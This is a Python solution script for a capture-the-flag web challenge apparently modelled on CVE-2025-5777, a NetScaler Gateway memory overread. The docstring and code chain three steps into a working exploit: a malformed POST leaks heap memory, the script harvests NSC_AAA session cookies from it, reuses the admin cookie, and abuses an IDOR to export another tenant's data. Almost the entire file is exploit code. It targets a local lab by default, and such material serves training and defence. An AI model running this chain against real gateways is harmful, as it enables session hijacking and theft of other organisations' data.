#!/usr/bin/env python3
"""Solution for web-citrix-bleed ("NetScaler Gateway", CVE-2025-5777).

Three bugs, in the order you meet them:

  1. Memory overread. The login handler copies the request body into a fixed
     buffer and replies with the buffer *and what was already in it*. A body
     with a parameter that has no `=` leaves the copy short, so the reply is
     stale heap — in the appliance, recent AAA cookies and session tickets.
  2. The gateway accepts a session cookie from any source address. Real kit
     ties NSC_AAA to the client; here a scraped cookie works from anywhere.
  3. /admin/export takes the tenant id from the query string and never checks
     it against the session's tenant scope — an IDOR behind an admin session.

So: scrape the cookie, become the admin, then ask for someone else's tenant.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8110]
"""
import argparse
import re
import sys
import urllib.error
import urllib.request

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")
TOKEN_RE = re.compile(r"NSC_AAA=([0-9a-f]{32})")


def post(url: str, body: str) -> str:
    req = urllib.request.Request(url, data=body.encode(),
                                 headers={"Content-Type": "application/x-www-form-urlencoded"})
    with urllib.request.urlopen(req, timeout=10) as r:
        return r.read().decode("latin-1", "replace")


def get(url: str, cookie: str | None = None) -> str:
    req = urllib.request.Request(url)
    if cookie:
        req.add_header("Cookie", cookie)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.read().decode("latin-1", "replace")
    except urllib.error.HTTPError as e:
        return e.read().decode("latin-1", "replace")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8110")
    a = ap.parse_args()
    base = a.url.rstrip("/")

    leaked = post(base + "/p/u/doAuthentication.do", "login")
    print(f"[*] malformed POST -> {len(leaked)} bytes, starts {leaked[:24]!r}")

    tokens = set(TOKEN_RE.findall(leaked))
    print(f"[*] {len(tokens)} session token(s) in the overread")

    # try each scraped cookie: the admin one opens /admin/tenants
    admin = None
    for tok in tokens:
        page = get(base + "/admin/tenants", f"NSC_AAA={tok}")
        if "acquisition" in page:
            admin = tok
            print(f"[*] NSC_AAA={tok} is the admin session")
            break
    if admin is None:
        print("[-] no usable session leaked")
        return 1

    tenants = get(base + "/admin/tenants", f"NSC_AAA={admin}")
    ids = re.findall(r"tenant=(\d+)", tenants)
    print(f"[*] admin console lists tenants {sorted(set(ids))}")

    # session scope says tenant 1; the export route does not check it
    out = get(base + f"/admin/export?tenant={max(int(i) for i in ids)}", f"NSC_AAA={admin}")
    print(f"[*] exported tenant {max(int(i) for i in ids)} as an admin scoped to tenant 1")
    m = FLAG_RE.search(out)
    if not m:
        print("[-] no flag in the export")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
